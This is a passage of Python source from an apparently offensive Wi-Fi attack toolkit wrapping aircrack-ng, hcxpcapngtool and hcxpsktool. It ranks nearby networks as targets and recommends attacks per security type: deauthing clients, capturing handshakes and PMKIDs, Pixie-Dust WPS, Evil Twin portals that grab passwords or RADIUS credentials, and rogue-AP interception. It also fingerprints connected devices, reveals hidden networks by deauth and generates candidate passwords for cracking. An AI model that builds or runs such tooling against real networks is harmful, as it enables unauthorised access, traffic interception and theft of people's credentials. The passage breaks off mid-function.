    aps = sorted(state["aps"], key=lambda a: _ap_power(a), reverse=True)
    counts = {}
    for st in state["stations"]:
        counts[st["bssid"].upper()] = counts.get(st["bssid"].upper(), 0) + 1
    _clear_screen()
    _top("// INSPECT", f"{GHOST}pick a network for full intel{RESET}")
    ranked = rank_targets(state)
    if ranked:
        _row(f" {NEON_GREEN}▶ hit these first{RESET} "
             f"{GHOST}(signal · clients · capture){RESET}")
        for _sc, a, why in ranked[:5]:
            _row(f"   {NEON_PINK}{str(a['essid'])[:20]:<20}{RESET} "
                 f"{GHOST}{why}{RESET}")
        _row("")
    for i, a in enumerate(aps[:24], 1):
        s = classify_security(a)
        rec = recommend_attack(a, state)
        cc = (NEON_GREEN if rec["confidence"] >= 60 else
              NEON_YELLOW if rec["confidence"] >= 35 else GHOST)
        _row(f" {NEON_CYAN}{i:>2}{RESET} {_sec_color(s['kind'])}{s['tag']:<5}"
             f"{RESET} {_signal_bars(a['power'])} {_dbm(a['power'])} "
             f"{NEON_PINK}{str(a['essid'])[:18]:<18}{RESET} "
             f"{cc}{rec['attack']} {rec['confidence']}%{RESET}")
    _bot()
    pick = ask_int("inspect #", 1, min(24, len(aps)), default=1)
    a = aps[pick - 1]
    s = classify_security(a)
    nclients = counts.get(a["bssid"].upper(), 0)
    inj = state.get("injection")
    # recommended path, honest + card-aware
    wps_fast = (a.get("wps_ver") and not a.get("wps_locked") and inj
                and state["tools"].get("pixiewps"))
    if s["kind"] in ("wpa_psk", "transition"):
        if wps_fast:
            rec = ("FASTEST: WPS is unlocked → Pixie-Dust (p) can pull the PSK in "
                   "seconds, no handshake/crack needed. Else capture a handshake "
                   "(2) → Smart crack (x).")
        elif nclients and inj:
            rec = ("Deauth a client (3) → capture the handshake (2) → Smart "
                   "crack (x). Or Evil Twin (e) for the password straight from a "
                   "user.")
        elif nclients:
            rec = ("Passive: Silent capture (z) — wait for a reconnect, no TX — "
                   "then Smart crack (x). (Your card can't deauth.)")
        else:
            rec = ("No clients yet: PMKID (5) is clientless (needs injection), "
                   "else Silent capture (z) wide-net and wait for a device.")
    elif s["kind"] == "wpa3_sae":
        rec = ("WPA3/SAE: no offline PSK. PMF blocks deauth. Online SAE / "
               "Dragonblood, or downgrade via a rogue transition-mode AP.")
    elif s["kind"] == "enterprise":
        rec = ("802.1X: no PSK. Evil Twin with an EAP-capturing portal (hostapd "
               "-wpe) to grab RADIUS creds / challenge-response.")
    elif s["kind"] == "wep":
        rec = "WEP: capture IVs and crack with aircrack-ng -K/PTW (minutes)."
    else:
        rec = ("Open/OWE: no password. Rogue-AP / captive-portal / MITM to "
               "harvest traffic or creds.")
    _clear_screen()
    _top(f"// {str(a['essid'])[:28]}", f"{_sec_color(s['kind'])}{s['label']}{RESET}")
    _row("")
    _row(f" {GHOST}BSSID    {RESET}{a['bssid']}  "
         f"{GHOST}{oui_vendor(a['bssid']) or ''}{RESET}")
    _row(f" {GHOST}channel  {RESET}{channel_detail(a)}   "
         f"{GHOST}signal {RESET}{_signal_bars(a['power'])} {_dbm(a['power'])}"
         f"{GHOST}dBm{RESET}")
    _row(f" {GHOST}cipher   {RESET}{a.get('cipher') or '?'}  "
         f"{GHOST}auth {RESET}{a.get('auth') or '?'}  "
         f"{GHOST}clients {RESET}{_cli_tag(nclients)}")
    pmf = "yes — deauth blocked" if s["pmf"] else "no / optional"
    crk = f"{NEON_GREEN}yes{RESET}" if s["psk_crackable"] else f"{RED}no{RESET}"
    _row(f" {GHOST}PMF      {RESET}{pmf}   {GHOST}offline-PSK-crackable {RESET}{crk}")
    # WPS state (fast-win flag) — from the passive wash screen on the last scan.
    if a.get("wps_ver"):
        wtxt = (f"{RED}locked{RESET}" if a.get("wps_locked")
                else f"{NEON_GREEN}UNLOCKED → Pixie-Dust fast win{RESET}")
        _row(f" {GHOST}WPS      {RESET}v{a.get('wps_ver')}  {wtxt}")
    # What we already hold for this target: a capture on disk and/or the key.
    _cap = _cap_for_ap(state, a)
    _key = (_cap_recovered_key(state, _cap, a.get("essid"), a.get("bssid"))
            if _cap else None)
    if _key:
        _row(f" {GHOST}status   {RESET}{NEON_GREEN}KEY RECOVERED{RESET} "
             f"{NEON_GREEN}{_key}{RESET}")
    elif _cap:
        _row(f" {GHOST}status   {RESET}{NEON_YELLOW}capture on disk{RESET} "
             f"{GHOST}{os.path.basename(_cap)} → just crack it{RESET}")
    # Fingerprinted client list — which devices are on it, strongest first (the
    # best deauth targets for a fast handshake).
    ap_clients = [c for c in state["stations"]
                  if c["bssid"].upper() == a["bssid"].upper()]
    if ap_clients:
        _now = time.time()
        _sep()
        _row(f" {NEON_CYAN}{BOLD}▸ DEVICES ON THIS NETWORK{RESET} "
             f"{GHOST}({len(ap_clients)} · busiest first){RESET}")
        # Busiest/most-recent first: a device with more frames that was heard more
        # recently is the live, worthwhile one (and the fastest handshake source).
        # Show EVERY device on the network — no cap.
        for c in sorted(ap_clients,
                        key=lambda c: (_sta_packets(c), _ap_power(c)),
                        reverse=True):
            vend, dcls = fingerprint_client(c)
            tag = " · ".join(t for t in (vend, dcls) if t) or "unknown device"
            _row(f"   {_signal_bars(c.get('power'))} "
                 f"{GHOST}{c.get('mac', '?')}{RESET}  {GHOST}{tag[:22]}{RESET}")
            _row(f"      {GHOST}{_sta_packets(c):>7} frames · last heard "
                 f"{RESET}{_age_tag(_sta_age(c, _now))}")
        _row(f"   {GHOST}activity = frames seen + recency; press [w] below for a"
             f"{RESET}")
        _row(f"   {GHOST}live packets-per-second meter per device{RESET}")
    _sep()
    _row(f" {NEON_CYAN}{BOLD}▸ SECURITY{RESET}")
    for ln in _wrap(s["verdict"], PANEL_W - 6):
        _row(f"   {GHOST}{ln}{RESET}")
    _row("")
    _row(f" {NEON_GREEN}{BOLD}▸ RECOMMENDED PATH{RESET}")
    for ln in _wrap(rec, PANEL_W - 6):
        _row(f"   {ln}")
    _bot()
    # Offer the live device-activity monitor, the signal locator, and — for a
    # cloaked network — a hidden-name reveal.
    live_ok = (not state.get("offline") and state.get("iface")
               and str(a.get("channel", "")).isdigit())
    hidden = _is_hidden(a)
    if live_ok:
        htag = "[h] reveal hidden name · " if hidden else ""
        choice = ask(f"[w] watch live device activity · {htag}[l] locate this "
                     "AP · [Enter] back", default="").strip().lower()
        if choice.startswith("w"):
            watch_devices(state, a)
        elif choice.startswith("h") and hidden:
            act = ask("reveal mode: [p]assive listen (silent) · [a]ctive "
                      "(1 deauth/s, faster)", default="p").strip().lower()
            reveal_hidden(state, a, seconds=30, active=act.startswith("a"))
            ask("press Enter", default="")
        elif choice.startswith("l"):
            signal_locator(state, a)
    elif ap_clients:
        # No live radio, but we have recorded devices — let them browse those.
        if ask("[w] show this network's devices (last scan) · [Enter] back",
               default="").strip().lower().startswith("w"):
            _static_devices(state, a)
    else:
        ask("press Enter", default="")


_METHOD_STEPS = [
    ("1 · RECON", NEON_CYAN, [
        "Scan (1) to map APs + clients; Inspect (u) any target for full intel.",
        "Card check (4) to confirm what your adapter can actually do.",
        "Set Scope (c) FIRST — keep every action on the targets you choose.",
    ]),
    ("2 · CHOOSE THE ATTACK BY SECURITY", NEON_PURPLE, [
        "WPA2-PSK → capture a handshake/PMKID, crack offline. (the usual path)",
        "WPA3-SAE → no offline PSK; PMF blocks deauth; online/downgrade only.",
        "Enterprise 802.1X → no PSK; Evil Twin + EAP capture.",
        "WEP → capture IVs, aircrack PTW.   Open/OWE → no key; rogue-AP/MITM.",
    ]),
    ("3 · GET KEY MATERIAL", NEON_YELLOW, [
        "With injection: Deauth (3) a client → Capture (2); or PMKID (5) "
        "clientless; or WPS (p) if enabled; or Evil Twin (e) for the password.",
        "Receive-only card: Silent capture (z) — one target or wide-net harvest, "
        "wait passively, zero TX. Your whole RF toolkit without injection.",
    ]),
    ("4 · CRACK", NEON_GREEN, [
        "Convert (6) → hashcat 22000.  Smart crack (x) runs the staged pipeline.",
        "Forge (g) a target-profiled wordlist first for human-chosen passwords.",
    ]),
    ("5 · REPORT", NEON_PINK, [
        "Verify (v) a capture is crackable before you rely on it.",
        "Results (r) lists recovered keys; Report (o) exports the deliverable.",
        "Noise map (n) tells you how loud each step is BEFORE you run it.",
    ]),
]


def do_method(state):
    """The professional Wi-Fi pentest kill chain, mapped to the panel's keys and
    honest about your card. Pure reference — transmits nothing."""
    _clear_screen()
    _top("// METHODOLOGY", f"{GHOST}the kill chain, mapped to the panel{RESET}")
    intro = ("A repeatable pro workflow. On a receive-only card the active steps "
             "are marked — passive capture + offline crack is your path.")
    for ln in _wrap(intro, PANEL_W - 4):
        _row(f" {GHOST}{ln}{RESET}")
    for title, col, lines in _METHOD_STEPS:
        _sep()
        _row(f" {col}{BOLD}{title}{RESET}")
        for item in lines:
            for j, ln in enumerate(_wrap(item, PANEL_W - 8)):
                _row(f"   {'• ' if j == 0 else '  '}{GHOST}{ln}{RESET}")
    _bot()
    ask("press Enter", default="")


RF_KEYS = {"1", "2", "3", "4", "5", "a", "p", "z", "e", "f", "j",
           "y", "h", "7", "0"}


def detect_platform():
    """Rough runtime platform: 'termux', 'android', or 'linux'."""
    env = os.environ
    if env.get("TERMUX_VERSION") or "com.termux" in env.get("PREFIX", ""):
        return "termux"
    try:
        rel = os.uname().release.lower()
    except AttributeError:
        rel = ""
    if "android" in rel or env.get("ANDROID_ROOT"):
        return "android"
    return "linux"


def _rf_capable():
    """RF ops need root, the aircrack-ng suite, and a wireless interface."""
    try:
        if os.geteuid() != 0:
            return False
    except AttributeError:
        return False
    if any(shutil.which(t) is None for t in REQUIRED):
        return False
    return bool(wireless_interfaces())


def _offline_reasons(forced):
    reasons = []
    if forced:
        return ["forced with --offline"]
    try:
        if os.geteuid() != 0:
            reasons.append("not running as root")
    except AttributeError:
        reasons.append("no root on this platform")
    if any(shutil.which(t) is None for t in REQUIRED):
        reasons.append("aircrack-ng suite not installed")
    elif not wireless_interfaces():
        reasons.append("no monitor-capable wireless interface")
    return reasons or ["RF stack unavailable"]


# ─── interactive navigation (arrows + mouse + hotkeys) ────────────────────────
# A real TUI navigator layered ON TOP of the existing key-driven model: arrow
# keys / mouse move a highlight, Enter or a click runs it, and typing a letter or
# number still jumps straight to that action. It is fully OPTIONAL and degrades
# safely — when stdin isn't a real terminal (piped, offline redirect, no termios)
# it falls back to the classic typed prompt, so nothing it adds can break the
# panel. Honesty is untouched: it renders the SAME _panel_model as every layout.
_TERMIOS_PRESENT = None   # resolved once — find_spec is not free to repeat


def _nav_available():
    """True only when real interactive keyboard/mouse navigation is possible.
    The termios-presence probe (importlib.find_spec) is resolved once and cached;
    only the cheap isatty() check runs on repeat calls."""
    global _TERMIOS_PRESENT
    if _TERMIOS_PRESENT is None:
        import importlib.util
        try:
            _TERMIOS_PRESENT = importlib.util.find_spec("termios") is not None
        except Exception:   # noqa: BLE001  (non-Linux / frozen import machinery)
            _TERMIOS_PRESENT = False
    if not _TERMIOS_PRESENT:
        return False
    try:
        return bool(sys.stdin.isatty() and sys.stdout.isatty())
    except Exception:   # noqa: BLE001
        return False


class _RawInput:
    """Context manager: put the terminal in cbreak mode (+ optional SGR mouse
    reporting) and restore it fully on exit. `.ok` is True only if that worked;
    the caller falls back to line input otherwise. Never leaves the terminal in
    a broken state — the finally-path always restores and disables mouse."""
    def __init__(self, mouse=False):
        self.mouse = mouse
        self.ok = False
        self._fd = None
        self._saved = None
        self._termios = None

    def __enter__(self):
        if not _nav_available():
            return self
        try:
            import termios
            import tty
            self._termios = termios
            self._fd = sys.stdin.fileno()
            self._saved = termios.tcgetattr(self._fd)
            tty.setcbreak(self._fd)   # terminal is now modified — must be restored
            # Alternate screen buffer: the menu lives in its own fixed viewport, so
            # redraws don't pollute scrollback and the frame stays anchored at home
            # — which keeps mouse-click rows exact and makes redraws flicker-free.
            sys.stdout.write("\033[?1049h")
            if self.mouse:
                # 1000 = button events, 1006 = SGR extended coords (>223 cols)
                sys.stdout.write("\033[?1000h\033[?1006h")
            sys.stdout.flush()
            self.ok = True
        except Exception:   # noqa: BLE001
            self.ok = False
        return self

    def __exit__(self, *exc):
        # Restore whenever we saved the original attrs — NOT only on a fully
        # successful enter. If a write/flush failed AFTER setcbreak, self.ok is
        # False but the terminal is still in cbreak; gating on self.ok would leak
        # a raw/no-echo shell. We saved attrs ⇒ we may have changed the tty ⇒ we
        # restore. Each step is best-effort so one failure can't skip the rest.
        if self._saved is None or self._termios is None:
            return False
        try:
            # Always disable mouse (even if we think it's off) so no stray
            # click sequence can leak into the next input() prompt.
            sys.stdout.write("\033[?1000l\033[?1002l\033[?1003l\033[?1006l")
            sys.stdout.write("\033[?1049l")          # leave the alternate screen
            sys.stdout.flush()
        except Exception:   # noqa: BLE001
            pass
        try:                 # drop pending bytes (e.g. a click's release)
            self._termios.tcflush(self._fd, self._termios.TCIFLUSH)
        except Exception:   # noqa: BLE001
            pass
        try:                 # the critical one: cooked mode back
            self._termios.tcsetattr(self._fd, self._termios.TCSADRAIN,
                                    self._saved)
        except Exception:   # noqa: BLE001
            pass
        return False


def _decode_escape(seq, mouse=True):
    """Decode the bytes AFTER an ESC into a navigation token. Pure + testable.
    Returns 'up'/'down'/'left'/'right'/'home'/'end'/'pgup'/'pgdn',
    ('click', x, y) for a left-button press, or None for anything to ignore."""
    simple = {"A": "up", "B": "down", "C": "right", "D": "left",
              "H": "home", "F": "end"}
    # SS3 application-cursor mode: ESC O A/B/C/D (and O H/F). Some terminals, tmux
    # and screen send arrows this way; without this they were silently dropped.
    if seq.startswith("O"):
        return simple.get(seq[1:2])
    if not seq.startswith("["):
        return None
    body = seq[1:]
    if body in simple:
        return simple[body]
    # Modified arrows/nav: ESC[1;5A (Ctrl), ESC[1;3C (Alt) … — the FINAL byte
    # decides the direction; the 1;<mod> prefix is just the modifier.
    if ";" in body and body[-1:] in simple:
        return simple[body[-1]]
    if body in ("1~", "7~"):
        return "home"
    if body in ("4~", "8~"):
        return "end"
    if body == "5~":
        return "pgup"
    if body == "6~":
        return "pgdn"
    if mouse and body.startswith("<") and body[-1:] in ("M", "m"):
        press = body[-1] == "M"
        try:
            b, x, y = (int(n) for n in body[1:-1].split(";"))
        except (ValueError, TypeError):
            return None
        if b == 64:
            return "up"          # wheel up
        if b == 65:
            return "down"        # wheel down
        if press and b < 64 and (b & 0b11) == 0:   # LEFT button press only
            return ("click", x, y)
        return None
    return None


_NAVDBG = "/home/skrtslothy/AIRCRACK/LANCUT/data/lancut/_navdebug.log"


def _navlog(s):
    """Optional nav-input trace — OFF unless LANCUT_NAVLOG is set in the env, so it
    never writes in normal use. Handy if a terminal ever mis-sends mouse sequences."""
    if not os.environ.get("LANCUT_NAVLOG"):
        return
    try:
        with open(_NAVDBG, "a", encoding="utf-8") as f:
            f.write(s + "\n")
    except OSError:
        pass


def _read_token(mouse=True):
    """Read ONE normalized token from a raw terminal. Blocks until input.
    Single chars come back lowercased; Enter→'enter', Ctrl-C→'q' (clean quit).

    Reads via os.read() on the raw fd (NOT buffered sys.stdin): the earlier mix of
    select()-on-fd with sys.stdin.read() was the real click bug — reading the ESC
    pulled the rest of a mouse report into Python's buffer where select() couldn't
    see it, so the reader bailed and the leftover bytes ('<0;9;8m') leaked out as
    the hotkeys 0 / m, launching functions on a click. os.read keeps the fd and
    select in sync so the whole sequence is always read as one unit."""
    import select
    fd = sys.stdin.fileno()

    def _rd(timeout=None):
        if timeout is not None:
            r, _, _ = select.select([fd], [], [], timeout)
            if not r:
                return ""
        try:
            b = os.read(fd, 1)
        except OSError:
            return ""
        return b.decode("latin1") if b else ""

    ch = _rd()
    if ch == "":
        return None
    if ch == "\x1b":                       # escape sequence (arrow / mouse)
        # Read the WHOLE CSI sequence up to its final byte (0x40–0x7E: 'M'/'m' for a
        # mouse report, 'A'/'B' for arrows, '~' for Home/PgUp).
        seq = ""
        while len(seq) < 64:
            c = _rd(0.3)
            if not c:
                break
            seq += c
            if seq == "[M":               # old X10 mouse: 3 raw bytes follow
                raw = (_rd(0.3) + _rd(0.3) + _rd(0.3))
                if mouse and len(raw) == 3 and (ord(raw[0]) - 32) & 0b11 == 0 \
                        and (ord(raw[0]) - 32) < 64:
                    return ("click", ord(raw[1]) - 32, ord(raw[2]) - 32)
                return "esc"
            if len(seq) >= 2 and seq[0] == "[" and 0x40 <= ord(c[-1]) <= 0x7E:
                break                      # CSI final byte → sequence complete
            if len(seq) == 2 and seq[0] == "O":
                break                      # SS3 arrow (ESC O A) → complete, no wait
        dec = _decode_escape(seq, mouse) or "esc"
        _navlog(f"ESC seq={seq!r} -> {dec!r}")
        return dec
    if ch in ("\r", "\n"):
        return "enter"
    if ch == "\x03":                       # Ctrl-C → quit the menu cleanly
        return "q"
    if ch == "\x7f":
        return "bs"
    if ord(ch) < 32:
        _navlog(f"char ctrl {ch!r} -> None")
        return None
    _navlog(f"char {ch!r} -> {ch.lower()!r}")
    return ch.lower()


def _nav_item_line(it, cur, w):
    """One navigator menu row. Highlighted when `cur`; greyed when not lit."""
    key, lbl, note = it["key"], it["label"], it["note"]
    star = f"{NEON_YELLOW} ★{RESET}" if it.get("star") and it["lit"] else ""
    if it["lit"]:
        kb = f"{NEON_CYAN}{BOLD}{key}{RESET}"
        name = f"{BOLD}{lbl}{RESET}" if cur else lbl
        ncol = GHOST
    else:
        kb = f"{GHOST}{key}{RESET}"
        name = f"{GHOST}{lbl}{RESET}"
        ncol = RED
    # Truncate the note so the whole row fits one terminal line — if any line
    # wrapped, the mouse row→action mapping would drift. 6 indent + 26 label col.
    avail = max(8, w - 32)
    if len(note) > avail:
        note = note[:avail - 1] + "…"
    left = f"{kb}  {name}{star}"
    body = _lpad(left, 26) + f"{ncol}{note}{RESET}"
    if cur:
        return (f"  {NEON_PINK}{BOLD}▸{RESET} "
                f"{NEON_PURPLE}❯{RESET} {body}")
    return f"      {body}"


def _nav_render(state, m):
    """Render the panel EXACTLY like the typed panel (_panel_body) — SAME look — and
    return (sectmap, overflow) so a mouse click maps to the section it fell in.
    Clicking a section toggles it (open/close); running a function is keyboard-only.
    Keeping a single renderer means turning clicking on never changes the look."""
    # A nav redraw fires on EVERY keystroke, and its output is captured to a
    # buffer below — so any in-place animation (the ≈0.2s gradient sweep) would
    # only add latency while being invisible. Force a static render here; the
    # animated first-draw still happens in the classic typed panel() path.
    m["animate"] = False
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        _panel_body(state, m)
    lines = buf.getvalue().split("\n")
    if lines and lines[-1] == "":
        lines.pop()
    # Map every screen row to the section it belongs to (the header line and the
    # rows beneath it), by spotting the section TITLE word in each rendered line.
    # Patterns are precompiled ONCE per redraw (not per line × per title) and the
    # ANSI-strip is a module-level compiled regex — no regex is built per frame.
    title_pats = [(t, re.compile(rf"\b{re.escape(t)}\b")) for t, _h, _g in m["menu"]]
    sectmap, cur = {}, None
    for i, ln in enumerate(lines, 1):
        plain = _ANSI_RE.sub("", ln)
        hit = next((t for t, pat in title_pats if pat.search(plain)), None)
        if hit:
            cur = hit
        if cur is not None:
            sectmap[i] = cur
    try:
        term_rows = shutil.get_terminal_size((80, 24)).lines
    except Exception:   # noqa: BLE001
        term_rows = 24
    overflow = max(0, len(lines) - term_rows)
    if _TTY:
        sys.stdout.write("\033[H" + "".join(ln + "\033[K\n" for ln in lines)
                         + "\033[J")
        sys.stdout.flush()
    else:
        print("\n".join(lines))
    return sectmap, overflow


def _nav_panel(state):
    """Interactive main menu: arrows + mouse + hotkeys. Returns the chosen action
    key (lowercase) or 'q'. Falls back to the classic typed panel if a real raw
    terminal isn't available, so it is always safe to call."""
    _navlog(f"_nav_panel called nav={state.get('nav')!r} "
            f"avail={_nav_available()}")
    if state.get("nav", "hybrid") == "classic" or not _nav_available():
        _navlog("-> classic fallback (nav=classic or not available)")
        return panel(state)
    m = _panel_model(state)

    def _visible(model):
        col = set(model.get("collapsed", []))
        return [it for t, _h, g in model["menu"] if t not in col for it in g]

    items = _visible(m)
    if not items and not any(True for _t, _h, g in m["menu"] for _ in g):
        return panel(state)
    idx = max(0, min(int(state.get("_nav_idx", 0) or 0),
                     max(0, len(items) - 1)))
    mouse_on = bool(state.get("nav_mouse", True))
    arrows_on = bool(state.get("nav_arrows", True))
    # Keyboard-driven: typing ANY action key runs it, even if its section is folded
    # (safe now that the mouse-byte leak is fixed — clicks can't masquerade as keys).
    allkeys = {it["key"] for _t, _h, g in m["menu"] for it in g}

    with _RawInput(mouse=mouse_on) as ri:
        if not ri.ok:                       # couldn't enter raw mode → classic
            return panel(state)
        _navlog(f"NAV_PANEL enter mouse_on={mouse_on} arrows_on={arrows_on}")
        while True:
            sectmap, overflow = _nav_render(state, m)
            tok = _read_token(mouse=mouse_on)
            _navlog(f"NAV tok={tok!r} overflow={overflow} "
                    f"sectmap={sorted(sectmap.items())}")
            if tok is None or tok == "esc":
                continue
            if tok == "q":
                state["_nav_idx"] = idx
                return "q"
            if tok == "enter":
                continue                       # keyboard-driven: type the key to run
            # No navigable rows (every section folded) → movement is a no-op
            # (prevents a modulo-by-zero on the wrap-around arrows).
            if not items and tok in ("up", "down", "left", "right", "pgup",
                                     "pgdn", "home", "end"):
                continue
            if arrows_on and tok in ("up", "left"):
                idx = (idx - 1) % len(items)
                continue
            if arrows_on and tok in ("down", "right"):
                idx = (idx + 1) % len(items)
                continue
            if arrows_on and tok == "pgup":
                idx = max(0, idx - 5)
                continue
            if arrows_on and tok == "pgdn":
                idx = min(len(items) - 1, idx + 5)
                continue
            if arrows_on and tok == "home":
                idx = 0
                continue
            if arrows_on and tok == "end":
                idx = len(items) - 1
                continue
            if isinstance(tok, tuple) and tok[0] == "click" and mouse_on:
                # Clicking ONLY opens/closes a section — it never runs a function.
                # A click anywhere in a section (header or a row) folds/unfolds it.
                y = tok[2] + overflow          # correct for a scrolled deck
                sect = sectmap.get(y)
                if sect is not None:
                    col = list(state.get("collapsed", []))
                    col.remove(sect) if sect in col else col.append(sect)
                    state["collapsed"] = col
                    save_settings(state)
                    m = _panel_model(state)
                    items = _visible(m)
                    idx = min(idx, max(0, len(items) - 1))
                continue
            if tok in ("t", "l"):            # on-the-fly theme/layout cycle
                (_cycle_theme if tok == "t" else _cycle_layout)(state)
                m = _panel_model(state)      # rebuild for the new look
                items = _visible(m)
                idx = min(idx, max(0, len(items) - 1))
                continue
            if isinstance(tok, str) and len(tok) == 1:       # hotkey run
                # Keyboard-driven: type the key to run its function. If its section
                # is open, also move the highlight there; folded sections run too.
                vis = {it["key"]: j for j, it in enumerate(items)}
                if tok in vis:
                    state["_nav_idx"] = vis[tok]
                    return tok
                if tok in allkeys:
                    return tok
            # unknown char / mouse residue: ignore and redraw


# ═══════════════════════════════════════════════════════════════════════════
# EXPANSION PACK — PMKID/PMF-proof attacks, one-key auto-pwn, advanced offline
# cracking, recon harvesting, mdk4 active toolkit, Enterprise EAP, wardrive +
# attack history. Every feature uses REAL installed tools or pure-stdlib logic;
# nothing is faked, and live-TX features gate honestly on capability.
# ═══════════════════════════════════════════════════════════════════════════

def has_pmkid(cap_file):
    """True if the capture holds a usable RSN PMKID (a WPA*01 hashcat line), read
    with hcxpcapngtool. A PMKID is CLIENTLESS and NOT blocked by PMF/802.11w — the
    attack that still works when deauth is dead. Honest False when none/absent."""
    if not (cap_file and os.path.exists(cap_file) and shutil.which("hcxpcapngtool")):
        return False
    if not _looks_like_pcap(cap_file):
        return False
    tmp = cap_file + ".pmkchk"
    try:
        subprocess.run(["hcxpcapngtool", "-o", tmp, cap_file],
                       capture_output=True, text=True, timeout=60)
        if not os.path.exists(tmp):
            return False
        with open(tmp, encoding="utf-8", errors="ignore") as fh:
            return any(ln.startswith("WPA*01*") for ln in fh)
    except (OSError, subprocess.SubprocessError):
        return False
    finally:
        try:
            os.remove(tmp)
        except OSError:
            pass


def has_crackable(cap_file, bssid=None):
    """Either a crackable 4-way handshake (WPA*02) OR a PMKID (WPA*01) — anything
    hashcat can actually crack. When hcxpcapngtool is present this is the
    GROUND-TRUTH hc22000 check (same source as handshake_quality / the cracker),
    so a loose aircrack-ng '(N handshake)' count can never mark an incomplete,
    uncrackable .cap as a catch and poison a capture-sweep / Crack-all batch with
    a hash that was never there. One conversion covers both the 4-way and the
    PMKID. Without hcxpcapngtool, fall back to the aircrack-ng handshake test."""
    if shutil.which("hcxpcapngtool"):
        return handshake_quality(cap_file, bssid)[1]
    return has_handshake(cap_file, bssid)


def handshake_quality(cap_file, bssid=None):
    """Honest capture-quality readout straight from hcxpcapngtool: which EAPOL
    messages (M1-M4) landed, how many genuinely crackable pairs were written to the
    22000 file, and any PMKID. Returns (summary_str, crackable_bool). It never
    claims a handshake that isn't really there — a capture with no written 22000
    line and no PMKID is reported as NOT crackable, so you know to keep listening
    instead of walking away with a useless .cap."""
    if not (cap_file and os.path.exists(cap_file)):
        return ("no capture file", False)
    if not shutil.which("hcxpcapngtool"):
        hs = has_handshake(cap_file, bssid)    # less detail, still honest
        return ("complete handshake present" if hs
                else "no complete handshake yet", hs)
    tmp = cap_file + ".qchk"
    fields, pmkid = {}, 0
    try:
        out = capture(["hcxpcapngtool", "-o", tmp, cap_file], timeout=120)
        for line in out.splitlines():
            m = re.match(r"EAPOL (M[1-4]) messages \(total\)\.*:\s*(\d+)", line)
            if m:
                fields[m.group(1)] = int(m.group(2))
            m = re.match(r"EAPOL pairs written to 22000.*?:\s*(\d+)", line)
            if m:
                fields["written"] = int(m.group(1))
            m = re.match(r"PMKID.*written to 22000.*?:\s*(\d+)", line)
            if m:
                pmkid += int(m.group(1))
        written = fields.get("written", 0)
        if os.path.exists(tmp):                # the hash file is the ground truth
            with open(tmp, encoding="utf-8", errors="ignore") as fh:
                for ln in fh:
                    if ln.startswith("WPA*01*"):
                        pmkid = max(pmkid, 1)
                    elif ln.startswith("WPA*02*"):
                        written = max(written, 1)
    except (OSError, subprocess.SubprocessError):
        hs = has_handshake(cap_file, bssid)
        return ("complete handshake present" if hs else "could not analyse", hs)
    finally:
        try:
            os.remove(tmp)
        except OSError:
            pass
    msgs = "".join(m for m in ("M1", "M2", "M3", "M4") if fields.get(m)) or "none"
    crackable = written > 0 or pmkid > 0
    bits = [f"EAPOL {msgs}"]
    if written:
        bits.append(f"{written} crackable pair(s)")
    if pmkid:
        bits.append(f"PMKID×{pmkid}")
    if not crackable:
        bits.append("NOT yet crackable (need an M2+M3 pair or a PMKID)")
    return (" · ".join(bits), crackable)


def rank_targets(state):
    """Score every in-scope, PSK-crackable AP for 'hit this FIRST' — strongest
    signal + most clients (faster handshake) + whether a capture is already on disk
    (then it's just a crack away). Fast: no per-AP subprocess (capture presence is a
    filename-tag check). Returns (score, ap, why) best-first. Honest — only ranks
    what the scan really saw, and respects scope."""
    cli = {}
    for s in state.get("stations", []):
        b = (s.get("bssid") or "").upper()
        cli[b] = cli.get(b, 0) + 1
    caps = [os.path.basename(c).upper() for c in list_captures(state.get("workdir", "."))]
    out = []
    for a in state.get("aps", []):
        if not in_scope(state, a) or not classify_security(a)["psk_crackable"]:
            continue
        try:
            pwr = int(a.get("power", -100))
        except (ValueError, TypeError):
            pwr = -100
        n = cli.get((a.get("bssid") or "").upper(), 0)
        tag = re.sub(r"[^0-9A-Fa-f]", "", a.get("bssid", ""))[-6:].upper()
        have = bool(tag and any(tag in c for c in caps))
        score = max(0, 100 + pwr) + min(n, 5) * 12 + (40 if have else 0)
        why = ("capture on disk → crack" if have
               else f"{n} client(s)" if n else "clientless → PMKID")
        out.append((score, a, f"{why} · {pwr}dBm"))
    out.sort(key=lambda x: x[0], reverse=True)
    return out


_KB_ROWS = ["1234567890", "qwertyuiop", "asdfghjkl", "zxcvbnm"]


def _keyboard_walks():
    """Keyboard-pattern passwords people really pick — full rows, reversals and
    zig-zag walks (qwerty, 1q2w3e4r, 1qaz2wsx, zxcvbnm…). Pure stdlib, deduped,
    WPA-length (>=8). Real high-yield candidates a plain wordlist often misses."""
    w = set()
    for r in _KB_ROWS:
        w.update([r, r[::-1], r + "123", r.capitalize(), r + r[:3]])
        for n in (10, 8):
            if len(r) >= n:
                w.add(r[:n]); w.add(r[:n][::-1])
    w.update(["1qaz2wsx", "1qaz2wsx3edc", "qazwsxedc", "1q2w3e4r", "1q2w3e4r5t",
              "q1w2e3r4", "zaq12wsx", "1qazxsw2", "qwerty123", "qwertyuiop",
              "asdfghjkl", "qweasdzxc", "123qweasd", "1234qwer", "qwer1234",
              "1qaz@wsx", "qwertyui", "asdfasdf", "zxcvbnm123"])
    return sorted(x for x in w if len(x) >= 8)


def _write_tmp_wordlist(workdir, name, words):
    """Write a deduped candidate list to a throwaway file; return its path or None."""
    words = [w for w in dict.fromkeys(words) if w]
    if not words:
        return None
    path = os.path.join(workdir, name)
    try:
        with open(path, "w", encoding="utf-8") as fh:
            fh.write("\n".join(words) + "\n")
        return path
    except OSError:
        return None


def hcx_psk_candidates(workdir, essid, bssid, cap=600000):
    """Generate weak/default-PSK candidates with hcxpsktool for THIS AP — it bakes
    in the real factory schemes of many ISPs/vendors. EVERY generator hcxpsktool
    ships is enabled for maximum vendor/router default coverage: NETGEAR/Orbi/Arlo,
    Spectrum/Charter, digit-10 (INFINITUM/ALHN/INEA/Vodafone/VIVACOM), PEGATRON/
    Vantiva (CBCI/HOME/XFSETUP=Xfinity/SPSETUP), Tenda/Nova/BrosTrend, EE/BrightBox
    (+EE-Hub), Altice/Optimum, ASUS RT-AC, WPS keys, US/EU dates, weak + simple
    patterns. hcxpsktool can emit tens of MILLIONS of lines, so we STREAM it and
    stop at `cap` unique WPA-length candidates (still ~1s to crack on a GPU).
    Returns a wordlist path or None. Real tool, real schemes — nothing invented."""
    if not shutil.which("hcxpsktool") or not essid:
        return None
    cmd = ["hcxpsktool", "-e", essid]
